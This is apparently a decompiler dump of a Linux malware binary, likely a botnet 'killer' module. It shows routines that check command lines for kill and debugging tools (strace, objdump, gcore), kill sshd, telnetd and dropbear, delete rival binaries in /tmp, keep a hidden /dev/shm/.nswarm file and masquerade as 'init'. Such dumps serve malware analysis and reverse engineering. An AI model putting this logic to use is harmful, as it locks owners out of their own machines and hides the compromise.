  uVar6 = FUN_080934c0(local_260,0);
  iVar2 = (int)uVar6;
  if (-1 < iVar2) {
    iVar4 = FUN_08093540(iVar2,local_220,0x1ff,(int)((ulonglong)uVar6 >> 0x20));
    uVar3 = FUN_080929c0(iVar2);
    if (0 < iVar4) {
      local_220[iVar4] = 0;
      pcVar5 = (char *)thunk_FUN_08084480(local_220,0x29,uVar3,uVar3);
      if (pcVar5 != (char *)0x0) {
        do {
          pcVar1 = pcVar5 + 1;
          pcVar5 = pcVar5 + 1;
        } while (*pcVar1 == ' ');
        if (*pcVar1 != '\0') {
          do {
            pcVar5 = pcVar5 + 1;
          } while (*pcVar5 == ' ');
        }
        uVar3 = FUN_080697a0(pcVar5);
        goto LAB_0805ab9b;
      }
    }
  }
  uVar3 = 0;
LAB_0805ab9b:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return uVar3;
}

// ---- FUN_0805ad15 @ 0805ad15 ----
bool __regparm3 FUN_0805ad15(int param_1,char *param_2)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 extraout_ECX_01;
  undefined4 extraout_ECX_02;
  undefined4 extraout_ECX_03;
  undefined4 extraout_ECX_04;
  undefined4 extraout_ECX_05;
  undefined4 extraout_ECX_06;
  undefined4 uVar5;
  char *pcVar6;
  undefined **ppuVar7;
  undefined4 *puVar8;
  undefined8 uVar9;
  undefined **local_28;
  int local_24;
  
  if (*param_2 == '\0') {
    return false;
  }
  iVar2 = FUN_08090a30();
  if (iVar2 == param_1) {
    return false;
  }
  iVar2 = FUN_08090a40();
  if (iVar2 == param_1) {
    return false;
  }
  iVar2 = FUN_0805910c();
  if (iVar2 != 0) {
    return false;
  }
  if (*param_2 == '\0') {
    return false;
  }
  ppuVar7 = &PTR_DAT_0818e820;
  uVar9 = FUN_0808e9b0(param_2);
  uVar5 = (undefined4)((ulonglong)uVar9 >> 0x20);
  uVar3 = (undefined4)uVar9;
  uVar4 = extraout_ECX;
  while (puVar1 = *ppuVar7, puVar1 != (undefined *)0x0) {
    ppuVar7 = ppuVar7 + 1;
    uVar9 = FUN_0804c71e(param_2,uVar3,puVar1,uVar5);
    uVar5 = (undefined4)((ulonglong)uVar9 >> 0x20);
    uVar4 = extraout_ECX_00;
    if ((int)uVar9 != -1) {
      return true;
    }
  }
  for (local_28 = &PTR_DAT_0818e804; pcVar6 = *local_28, pcVar6 != (char *)0x0;
      local_28 = local_28 + 1) {
    if (*pcVar6 != '\0') {
      uVar9 = FUN_0804c71e(param_2,uVar3,pcVar6,uVar4);
      uVar4 = (undefined4)((ulonglong)uVar9 >> 0x20);
      if ((int)uVar9 != -1) {
        return true;
      }
      iVar2 = thunk_FUN_08084480(pcVar6,0x2f,uVar4,uVar4);
      if (iVar2 != 0) {
        pcVar6 = (char *)(iVar2 + 1);
      }
      uVar4 = extraout_ECX_01;
      if ((*pcVar6 != '\0') &&
         (iVar2 = FUN_0804c71e(param_2,uVar3,pcVar6,iVar2), uVar4 = extraout_ECX_02, iVar2 != -1)) {
        return true;
      }
    }
  }
  for (puVar8 = &DAT_0819dd40; pcVar6 = (char *)*puVar8, pcVar6 != (char *)0x0; puVar8 = puVar8 + 1)
  {
    local_28 = (undefined **)thunk_FUN_08084480(pcVar6,0x2f,local_28,local_28);
    if (local_28 != (undefined **)0x0) {
      pcVar6 = (char *)((int)local_28 + 1);
    }
    if (*pcVar6 != '\0') {
      iVar2 = FUN_0804c71e(param_2,uVar3,pcVar6,local_28);
      local_28 = (undefined **)(iVar2 + 1);
      if (local_28 != (undefined **)0x0) {
        return true;
      }
    }
  }
  for (puVar8 = &DAT_0819de60; pcVar6 = (char *)*puVar8, pcVar6 != (char *)0x0; puVar8 = puVar8 + 1)
  {
    local_28 = (undefined **)thunk_FUN_08084480(pcVar6,0x2f,local_28,local_28);
    if (local_28 != (undefined **)0x0) {
      pcVar6 = (char *)((int)local_28 + 1);
    }
    if (*pcVar6 != '\0') {
      iVar2 = FUN_0804c71e(param_2,uVar3,pcVar6,local_28);
      local_28 = (undefined **)(iVar2 + 1);
      if (local_28 != (undefined **)0x0) {
        return true;
      }
    }
  }
  if (*param_2 != '\0') {
    uVar4 = FUN_0808e9b0(param_2);
    for (local_24 = 0; local_24 < DAT_08198760; local_24 = local_24 + 1) {
      iVar2 = FUN_0805ac1d();
      if (iVar2 != 0) goto LAB_0805aebd;
    }
    FUN_08090a30();
    iVar2 = FUN_0805ac1d();
    if (iVar2 == 0) {
      FUN_08090a40();
      iVar2 = FUN_0805ac1d();
      if (iVar2 == 0) {
        return false;
      }
    }
LAB_0805aebd:
    if (*param_2 != '\0') {
      iVar2 = FUN_08087140(param_2,&DAT_08141cd4,4,uVar4);
      if (iVar2 == 0) {
        if (param_2[4] == ' ') {
          return true;
        }
        if (param_2[4] == '-') {
          return true;
        }
      }
      uVar4 = FUN_0808e9b0(param_2);
      iVar2 = FUN_0804c71e(param_2,uVar4,"killall");
      if (iVar2 != -1) {
        return true;
      }
      uVar9 = FUN_0804c71e(param_2,uVar4,"pkill",extraout_ECX_03);
      if ((int)uVar9 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"kill -",(int)((ulonglong)uVar9 >> 0x20));
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,&DAT_08141cd3,0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"kill(",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,&DAT_08141cdf,0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"rmdir",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"unlink",0);
      if (iVar2 != -1) {
        return true;
      }
      uVar9 = FUN_0804c71e(param_2,uVar4,"chattr",extraout_ECX_04);
      if ((int)uVar9 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"chmod 0",(int)((ulonglong)uVar9 >> 0x20));
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"taskkill",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"gcore",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"systemctl stop",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"service stop",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"systemctl disable",0);
      if (iVar2 != -1) {
        return true;
      }
      uVar9 = FUN_0804c71e(param_2,uVar4,&DAT_08141d36,extraout_ECX_05);
      if ((int)uVar9 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,&DAT_08141d3b,(int)((ulonglong)uVar9 >> 0x20));
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"strace",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"ltrace",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,&DAT_08141d4e,0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"objdump",0);
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"readelf",0);
      if (iVar2 != -1) {
        return true;
      }
      uVar9 = FUN_0804c71e(param_2,uVar4,"strings ",extraout_ECX_06);
      if ((int)uVar9 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,&DAT_08141d6b,(int)((ulonglong)uVar9 >> 0x20));
      if (iVar2 != -1) {
        return true;
      }
      iVar2 = FUN_0804c71e(param_2,uVar4,"hexdump",0);
      return iVar2 != -1;
    }
  }
  return false;
}

// ---- FUN_0805b19b @ 0805b19b ----
undefined4 __regparm3
FUN_0805b19b(undefined4 param_1,undefined4 *param_2,undefined4 *param_3,undefined4 *param_4)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  char *pcVar4;
  undefined4 uVar5;
  undefined4 extraout_ECX;
  undefined4 extraout_EDX;
  char *pcVar6;
  int in_GS_OFFSET;
  undefined1 *puVar7;
  char *local_274 [4];
  undefined4 local_264;
  undefined1 local_260 [64];
  undefined1 local_220 [512];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805b1ac;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  FUN_08096720(local_260,0x40,2,0x40,"/proc/%d/stat",param_1);
  iVar1 = FUN_080934c0(local_260,0);
  if (-1 < iVar1) {
    puVar7 = local_220;
    iVar2 = FUN_08093540(iVar1,puVar7,0x1ff,extraout_ECX,puVar7);
    FUN_080929c0(iVar1);
    if (0 < iVar2) {
      local_220[iVar2] = 0;
      iVar1 = thunk_FUN_08084480(puVar7,0x29,extraout_EDX,extraout_EDX);
      if (iVar1 != 0) {
        pcVar3 = (char *)(iVar1 + 1);
        iVar1 = 0;
        pcVar6 = pcVar3;
        do {
          for (; *pcVar6 == ' '; pcVar6 = pcVar6 + 1) {
          }
          pcVar4 = (char *)FUN_08069f40(pcVar6,local_274,10,pcVar3);
          pcVar3 = local_274[0];
          if (local_274[0] == pcVar6) goto LAB_0805b276;
          iVar1 = iVar1 + 1;
          local_274[iVar1] = pcVar4;
          pcVar6 = pcVar3;
        } while (iVar1 != 4);
        *param_2 = local_274[2];
        *param_3 = local_274[3];
        *param_4 = local_264;
        uVar5 = 0;
        goto LAB_0805b2c0;
      }
    }
  }
LAB_0805b276:
  uVar5 = 0xffffffff;
LAB_0805b2c0:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return uVar5;
  }
  FUN_08096780();
}

// ---- FUN_0805b619 @ 0805b619 ----
void __regparm3 FUN_0805b619(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 uVar4;
  char **ppcVar5;
  int iVar6;
  int in_GS_OFFSET;
  undefined1 uVar7;
  char cVar8;
  char cVar9;
  undefined8 uVar10;
  undefined1 auStack_5c [8];
  undefined4 uStack_54;
  undefined4 uStack_50;
  char *local_4c;
  char *apcStack_48 [2];
  undefined4 uStack_40;
  undefined1 auStack_3c [8];
  undefined4 local_34;
  undefined4 local_30;
  undefined1 local_24 [4];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805b626;
  ppcVar5 = (char **)auStack_3c;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  uStack_40 = 0x805b645;
  local_34 = param_3;
  local_30 = param_2;
  uVar10 = FUN_08090480();
  cVar9 = '\0';
  cVar8 = (int)uVar10 < 0;
  uVar7 = (int)uVar10 == 0;
  if ((bool)uVar7) {
    local_4c = "/dev/null";
    apcStack_48[0] = (char *)0x1;
    uStack_50 = 0x805b659;
    uStack_40 = extraout_ECX;
    pcVar1 = (char *)FUN_080934c0();
    if (-1 < (int)pcVar1) {
      apcStack_48[0] = (char *)0x1;
      uStack_50 = 0x805b66c;
      local_4c = pcVar1;
      uStack_40 = extraout_ECX_00;
      FUN_080929e0();
      apcStack_48[0] = (char *)0x2;
      uStack_50 = 0x805b676;
      local_4c = pcVar1;
      FUN_080929e0();
      uStack_50 = 0x805b67e;
      local_4c = pcVar1;
      FUN_080929c0();
    }
    local_4c = (char *)0x0;
    uStack_50 = local_34;
    uStack_54 = local_30;
    FUN_0808fe80();
    cVar9 = SCARRY4((int)auStack_5c,0x14);
    cVar8 = (int)apcStack_48 < 0;
    uVar7 = &stack0x00000000 == (undefined1 *)0x48;
    ppcVar5 = &local_4c;
    local_4c = (char *)0x7f;
    uStack_50 = 0x805b69d;
    uVar10 = FUN_0808fd10();
  }
  uVar4 = (undefined4)((ulonglong)uVar10 >> 0x20);
  iVar2 = (int)uVar10;
  if (!(bool)uVar7 && cVar9 == cVar8) {
    iVar6 = 8;
    do {
      *(undefined4 *)((int)ppcVar5 + -4) = uVar4;
      *(undefined4 *)((int)ppcVar5 + -8) = 1;
      *(undefined1 **)((int)ppcVar5 + -0xc) = local_24;
      *(int *)((int)ppcVar5 + -0x10) = iVar2;
      *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b6b3;
      iVar3 = FUN_080928e0();
      if (iVar3 == iVar2) goto LAB_0805b6e4;
      *(undefined4 *)((int)ppcVar5 + -0x10) = 1;
      *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b6c4;
      uVar10 = FUN_080913e0();
      uVar4 = (undefined4)((ulonglong)uVar10 >> 0x20);
      iVar6 = iVar6 + -1;
    } while (iVar6 != 0);
    *(int *)((int)ppcVar5 + -4) = (int)uVar10;
    *(int *)((int)ppcVar5 + -8) = (int)uVar10;
    *(undefined4 *)((int)ppcVar5 + -0xc) = 9;
    *(int *)((int)ppcVar5 + -0x10) = iVar2;
    *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b6d4;
    FUN_08069650();
    *(undefined4 *)((int)ppcVar5 + -8) = 0;
    *(undefined4 *)((int)ppcVar5 + -0xc) = 0;
    *(int *)((int)ppcVar5 + -0x10) = iVar2;
    *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b6e1;
    FUN_080928e0();
  }
LAB_0805b6e4:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    *(undefined4 *)((int)ppcVar5 + -4) = 0x805b6f5;
    FUN_08096780();
  }
  return;
}

// ---- FUN_0805b6fd @ 0805b6fd ----
void __regparm3 FUN_0805b6fd(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  char *pcVar1;
  int iVar2;
  int iVar3;
  int extraout_ECX;
  undefined4 uVar4;
  char **ppcVar5;
  int iVar6;
  int in_GS_OFFSET;
  undefined1 uVar7;
  char cVar8;
  char cVar9;
  undefined8 uVar10;
  undefined1 auStack_5c [8];
  undefined4 uStack_54;
  undefined4 uStack_50;
  char *local_4c;
  char *pcStack_48;
  int iStack_44;
  int iStack_40;
  undefined1 auStack_3c [8];
  undefined4 local_34;
  undefined4 local_30;
  undefined1 local_24 [4];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805b70a;
  ppcVar5 = (char **)auStack_3c;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iStack_40 = 0x805b729;
  local_34 = param_3;
  local_30 = param_2;
  uVar10 = FUN_08090480();
  iVar2 = (int)uVar10;
  cVar9 = '\0';
  cVar8 = iVar2 < 0;
  uVar7 = iVar2 == 0;
  if ((bool)uVar7) {
    local_4c = "/dev/null";
    pcStack_48 = (char *)0x2;
    uStack_50 = 0x805b73d;
    iStack_44 = iVar2;
    iStack_40 = iVar2;
    pcVar1 = (char *)FUN_080934c0();
    if (pcVar1 != (char *)0xffffffff) {
      pcStack_48 = (char *)0x0;
      uStack_50 = 0x805b751;
      local_4c = pcVar1;
      iStack_44 = extraout_ECX;
      iStack_40 = extraout_ECX;
      FUN_080929e0();
      pcStack_48 = (char *)0x1;
      uStack_50 = 0x805b75b;
      local_4c = pcVar1;
      FUN_080929e0();
      pcStack_48 = (char *)0x2;
      uStack_50 = 0x805b765;
      local_4c = pcVar1;
      FUN_080929e0();
      uStack_50 = 0x805b76d;
      local_4c = pcVar1;
      FUN_080929c0();
    }
    local_4c = (char *)0x0;
    uStack_50 = local_34;
    uStack_54 = local_30;
    FUN_0808fe80();
    cVar9 = SCARRY4((int)auStack_5c,0x14);
    cVar8 = (int)&pcStack_48 < 0;
    uVar7 = &stack0x00000000 == (undefined1 *)0x48;
    ppcVar5 = &local_4c;
    local_4c = (char *)0x1;
    uStack_50 = 0x805b78c;
    uVar10 = FUN_0808fd10();
  }
  uVar4 = (undefined4)((ulonglong)uVar10 >> 0x20);
  iVar2 = (int)uVar10;
  if (!(bool)uVar7 && cVar9 == cVar8) {
    iVar6 = 8;
    do {
      *(undefined4 *)((int)ppcVar5 + -4) = uVar4;
      *(undefined4 *)((int)ppcVar5 + -8) = 1;
      *(undefined1 **)((int)ppcVar5 + -0xc) = local_24;
      *(int *)((int)ppcVar5 + -0x10) = iVar2;
      *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b7a2;
      iVar3 = FUN_080928e0();
      if ((iVar2 == iVar3) || (iVar3 == -1)) goto LAB_0805b7d6;
      *(undefined4 *)((int)ppcVar5 + -0x10) = 1;
      *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b7b6;
      uVar10 = FUN_080913e0();
      uVar4 = (undefined4)((ulonglong)uVar10 >> 0x20);
      iVar6 = iVar6 + -1;
    } while (iVar6 != 0);
    *(int *)((int)ppcVar5 + -4) = (int)uVar10;
    *(int *)((int)ppcVar5 + -8) = (int)uVar10;
    *(undefined4 *)((int)ppcVar5 + -0xc) = 9;
    *(int *)((int)ppcVar5 + -0x10) = iVar2;
    *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b7c6;
    FUN_08069650();
    *(undefined4 *)((int)ppcVar5 + -8) = 0;
    *(undefined4 *)((int)ppcVar5 + -0xc) = 0;
    *(int *)((int)ppcVar5 + -0x10) = iVar2;
    *(undefined4 *)((int)ppcVar5 + -0x14) = 0x805b7d3;
    FUN_080928e0();
  }
LAB_0805b7d6:
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    *(undefined4 *)((int)ppcVar5 + -4) = 0x805b7e7;
    FUN_08096780();
  }
  return;
}

// ---- FUN_0805b856 @ 0805b856 ----
void __regparm3 FUN_0805b856(undefined4 param_1)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  int in_GS_OFFSET;
  undefined1 local_60 [64];
  int local_20;
  undefined4 uStack_14;
  
  iVar3 = 5;
  uStack_14 = 0x805b866;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  uVar1 = param_1;
  do {
    FUN_08069650(param_1,9,uVar1,uVar1);
    FUN_08095010(50000);
    FUN_08096720(local_60,0x40,2,0x40,"/proc/%d",param_1);
    iVar2 = FUN_08092900(local_60,0);
    if (iVar2 != 0) break;
    iVar3 = iVar3 + -1;
    uVar1 = 0;
  } while (iVar3 != 0);
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    FUN_08096780();
  }
  return;
}

// ---- FUN_0805b8e4 @ 0805b8e4 ----
void FUN_0805b8e4(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  byte bVar4;
  undefined8 uVar5;
  
  bVar4 = 0;
  FUN_08093790("/dev/shm/.nswarm");
  uVar5 = FUN_080934c0("/dev/shm/.nswarm",0xc2,0x180);
  uVar2 = (undefined4)((ulonglong)uVar5 >> 0x20);
  iVar1 = (int)uVar5;
  DAT_08191288 = iVar1;
  if (-1 < iVar1) {
    FUN_08094230(iVar1,0x30,uVar2,uVar2);
    DAT_081999a0 = (undefined4 *)FUN_08094a40(0,0x30,3,1,iVar1,0);
    if (DAT_081999a0 == (undefined4 *)0xffffffff) {
      DAT_081999a0 = (undefined4 *)0x0;
    }
    else {
      puVar3 = DAT_081999a0;
      for (iVar1 = 0xc; iVar1 != 0; iVar1 = iVar1 + -1) {
        *puVar3 = 0;
        puVar3 = puVar3 + (uint)bVar4 * -2 + 1;
      }
    }
  }
  return;
}

// ---- FUN_0805ba2b @ 0805ba2b ----
undefined4 FUN_0805ba2b(void)

{
  int iVar1;
  undefined *puVar2;
  int iVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  int iVar9;
  int extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined **ppuVar10;
  undefined1 *puVar11;
  uint *puVar12;
  int in_GS_OFFSET;
  byte bVar13;
  undefined8 uVar14;
  int local_2178;
  int local_2174;
  byte local_2170;
  undefined4 local_2160;
  undefined4 local_215c;
  undefined1 local_2158 [16];
  uint local_2148;
  uint local_2100 [8];
  int aiStack_20e0 [8];
  uint local_20c0 [32];
  undefined1 local_2040 [16];
  undefined1 local_2030 [16];
  uint local_2020;
  ushort auStack_201c [4];
  int iStack_2014;
  char local_2010 [4080];
  undefined1 local_1020 [4096];
  int local_20;
  
  bVar13 = 0;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar3 = FUN_08095710(0x800);
  if (-1 < iVar3) {
    uVar4 = 0;
    local_2174 = 0;
    for (ppuVar10 = &PTR_s__tmp_0818e4f0; puVar2 = *ppuVar10, puVar2 != (undefined *)0x0;
        ppuVar10 = ppuVar10 + 1) {
      if (local_2174 == 8) goto LAB_0805bb91;
      uVar4 = FUN_080935d0(puVar2,local_2158,uVar4,uVar4);
      if (((uVar4 == 0) && (uVar4 = local_2148 & 0xf000, uVar4 == 0x4000)) &&
         (uVar4 = FUN_080956e0(iVar3,puVar2,0x188,0x4000), -1 < (int)uVar4)) {
        local_2100[local_2174] = uVar4;
        aiStack_20e0[local_2174] = (int)puVar2;
        local_2174 = local_2174 + 1;
      }
    }
    if (local_2174 != 0) {
LAB_0805bb91:
      do {
        puVar12 = local_20c0;
        for (iVar9 = 0x20; iVar9 != 0; iVar9 = iVar9 + -1) {
          *puVar12 = 0;
          puVar12 = puVar12 + (uint)bVar13 * -2 + 1;
        }
        iVar9 = FUN_08096540(iVar3);
        local_2170 = (byte)iVar3;
        local_215c = 500000;
        local_20c0[iVar9] = local_20c0[iVar9] | 1 << (local_2170 & 0x1f);
        local_2160 = 0;
        iVar9 = FUN_08094f00(iVar3 + 1,local_20c0,0,0,&local_2160);
      } while ((iVar9 < 1) || (iVar9 = FUN_08093540(iVar3,&local_2020,0x1000,puVar12), iVar9 < 1));
      local_2178 = 0;
LAB_0805bb5f:
      iVar1 = *(int *)((int)&iStack_2014 + local_2178) + 0x10 + local_2178;
      if (((*(int *)((int)&iStack_2014 + local_2178) != 0) && (local_2010[local_2178] != '\0')) &&
         ((*(ushort *)((int)auStack_201c + local_2178) & 0x188) != 0)) {
        ppuVar10 = &PTR_DAT_0818e4d8;
        iVar6 = iVar1;
        do {
          puVar2 = *ppuVar10;
          if (puVar2 == (undefined *)0x0) {
            iVar6 = 0;
            goto LAB_0805bc67;
          }
          ppuVar10 = ppuVar10 + 1;
          iVar5 = thunk_FUN_08084380(local_2010 + local_2178,puVar2,iVar6,iVar6);
          iVar6 = extraout_ECX;
        } while (iVar5 != 0);
      }
      goto LAB_0805bb83;
    }
    FUN_080929c0(iVar3);
  }
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return 0;
  }
  FUN_08096780();
  while (iVar6 = iVar6 + 1, iVar6 != local_2174) {
LAB_0805bc67:
    if (local_2100[iVar6] == *(uint *)((int)&local_2020 + local_2178)) {
      iVar6 = aiStack_20e0[iVar6];
      if (iVar6 == 0) break;
      puVar11 = local_1020;
      FUN_08096720(puVar11,0x1000,2,0x1000,"%s/%s",iVar6,local_2010 + local_2178,
                   *(uint *)((int)&local_2020 + local_2178));
      uVar14 = FUN_08059759();
      uVar8 = (undefined4)((ulonglong)uVar14 >> 0x20);
      if ((int)uVar14 != 0) break;
      iVar5 = FUN_080935d0(puVar11,local_2158,uVar8,uVar8);
      if ((iVar5 == 0) && (iVar5 = FUN_080934c0(puVar11,0,0,0), -1 < iVar5)) {
        puVar11 = local_2040;
        iVar7 = FUN_08093540(iVar5,puVar11,0x10,iVar5);
        uVar8 = FUN_080929c0(iVar5);
        if ((iVar7 == 0x10) && (iVar5 = FUN_080934c0("/proc/self/exe",0,uVar8,uVar8), -1 < iVar5)) {
          iVar7 = FUN_08093540(iVar5,local_2030,0x10,iVar5);
          uVar8 = FUN_080929c0(iVar5);
          if ((iVar7 == 0x10) &&
             (iVar5 = thunk_FUN_080840e0(puVar11,local_2030,0x10,uVar8), iVar5 == 0)) break;
        }
      }
      iVar5 = FUN_08059661();
      if (iVar5 == 0) {
        iVar5 = FUN_08084a50(iVar6,"/tmp",puVar11,puVar11);
        if (iVar5 == 0) {
          uVar14 = FUN_08084a50(iVar6,&DAT_08141c8f,extraout_ECX_00,extraout_ECX_00);
          uVar8 = (undefined4)((ulonglong)uVar14 >> 0x20);
          iVar5 = (int)uVar14;
          if ((iVar5 == 0) && (iVar5 = FUN_08084a50(iVar6,"/local",uVar8,uVar8), iVar5 == 0)) break;
        }
        iVar6 = FUN_080935d0(local_1020,local_2158,iVar5,iVar5);
        if ((iVar6 != 0) || ((local_2148 & 0x40) == 0)) break;
      }
      FUN_0805a000();
      FUN_08093790(local_1020);
      break;
    }
  }
LAB_0805bb83:
  local_2178 = iVar1;
  if (iVar9 <= iVar1) goto LAB_0805bb91;
  goto LAB_0805bb5f;
}

// ---- FUN_0805c11a @ 0805c11a ----
void FUN_0805c11a(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined4 extraout_ECX;
  undefined4 uVar5;
  int in_GS_OFFSET;
  undefined8 uVar6;
  int local_60;
  int local_50 [3];
  int local_44;
  undefined1 local_40 [32];
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x805c12b;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  local_50[0] = 0;
  FUN_0805b19b(local_50);
  iVar4 = local_50[0];
  if ((local_50[0] != 0) && (iVar1 = FUN_0808faf0("/proc"), iVar1 != 0)) {
    while (iVar2 = FUN_0808fc00(iVar1), iVar2 != 0) {
      if ((((byte)(*(char *)(iVar2 + 0xb) - 0x31U) < 9) &&
          (iVar2 = FUN_080697a0(iVar2 + 0xb), 1 < iVar2)) &&
         (iVar3 = FUN_08090a30(), iVar3 != iVar2)) {
        local_44 = 0;
        iVar3 = FUN_0805b19b(&local_44);
        if ((iVar3 == 0) && (iVar4 == local_44)) {
          FUN_08069650(iVar2,9,iVar4,iVar4);
          FUN_0805c0bb();
        }
      }
    }
    FUN_0808f8a0(iVar1);
  }
  iVar4 = FUN_0805aae0();
  local_60 = 0xb;
  while( true ) {
    if (((iVar4 < 2) || (iVar1 = FUN_0805abb4(), iVar1 != 0)) ||
       (local_60 = local_60 + -1, local_60 == 0)) goto LAB_0805c41c;
    uVar6 = FUN_0805a39a();
    uVar5 = (undefined4)((ulonglong)uVar6 >> 0x20);
    if ((int)uVar6 != 0) break;
LAB_0805c40a:
    iVar4 = FUN_0805aae0();
  }
  iVar1 = FUN_0804c42d(local_40,"sshd",uVar5,uVar5);
  if ((((iVar1 == 0) && (iVar1 = FUN_0804c42d(local_40,"dropbear",0,0), iVar1 == 0)) &&
      (iVar1 = FUN_0804c42d(local_40,"telnetd",0,0), iVar1 == 0)) &&
     ((iVar1 = FUN_0804c42d(local_40,"in.telnetd",0,0), iVar1 == 0 &&
      (iVar1 = FUN_0804c42d(local_40,"login",0,0), iVar1 == 0)))) {
    uVar6 = FUN_0804c42d(local_40,"sh",extraout_ECX,extraout_ECX);
    uVar5 = (undefined4)((ulonglong)uVar6 >> 0x20);
    iVar1 = (int)uVar6;
    if ((iVar1 == 0) &&
       ((iVar1 = FUN_0804c42d(local_40,"bash",uVar5,uVar5), iVar1 == 0 &&
        (iVar1 = FUN_0804c42d(local_40,&DAT_081427e2,0,0), iVar1 == 0)))) goto LAB_0805c40a;
  }
  FUN_08069650(iVar4,9,iVar1,iVar1);
  FUN_0805c0bb();
LAB_0805c41c:
  if (local_20 == *(int *)(in_GS_OFFSET + 0x14)) {
    return;
  }
  FUN_08096780();
}

// ---- FUN_0805c4e0 @ 0805c4e0 ----
void FUN_0805c4e0(void)

{
  char *pcVar1;
  int iVar2;
  undefined1 *puVar3;
  undefined4 extraout_ECX;
  undefined4 extraout_ECX_00;
  undefined4 extraout_ECX_01;
  undefined4 uVar4;
  undefined1 *puVar5;
  int iVar6;
  int unaff_EDI;
  int in_GS_OFFSET;
  undefined1 uVar7;
  char cVar8;
  char cVar9;
  undefined8 uVar10;
  undefined1 auStack_303c [8];
  char *local_3034;
  int local_3030;
  undefined1 *local_3028;
  undefined4 local_3024;
  undefined1 local_3020 [4096];
  undefined1 local_2020 [4096];
  char local_1020 [4096];
  undefined4 local_20;
  
  puVar3 = auStack_303c;
  local_20 = *(undefined4 *)(in_GS_OFFSET + 0x14);
  FUN_080913c0();
  FUN_080955a0(0xf,"init",extraout_ECX,extraout_ECX);
  iVar2 = 0;
  do {
    iVar6 = iVar2 + 1;
    FUN_080929c0(iVar2);
    iVar2 = iVar6;
  } while (iVar6 != 0x400);
  local_3034 = "%s";
  FUN_0806b070(local_3020,0x1000,"%s",&DAT_0819a9c0);
  iVar2 = FUN_08093570("/proc/self/exe",local_2020,0xfff);
  if (0 < iVar2) {
    local_2020[iVar2] = 0;
    unaff_EDI = FUN_08095710(0x800);
    pcVar1 = local_3034;
    puVar3 = auStack_303c;
    iVar2 = local_3030;
    if (unaff_EDI < 0) goto LAB_0805c60f;
    local_3034 = local_1020;
    FUN_0806b070(local_3034,0x1000,pcVar1,local_3020);
    puVar3 = (undefined1 *)thunk_FUN_08084480(local_3034,0x2f);
    if (puVar3 != (undefined1 *)0x0) {
      *puVar3 = 0;
    }
    FUN_080956e0(unaff_EDI,local_3034,0x240,extraout_ECX_00);
    puVar3 = auStack_303c;
    iVar2 = local_3030;
    goto LAB_0805c60f;
  }
LAB_0805c599:
  cVar9 = SBORROW4((int)puVar3,0xc);
  cVar8 = (int)(puVar3 + -0xc) < 0;
  uVar7 = puVar3 == (undefined1 *)0xc;
  *(undefined4 *)(puVar3 + -0x10) = 0;
  puVar5 = puVar3;
  do {
    puVar3 = puVar5 + -0x10;
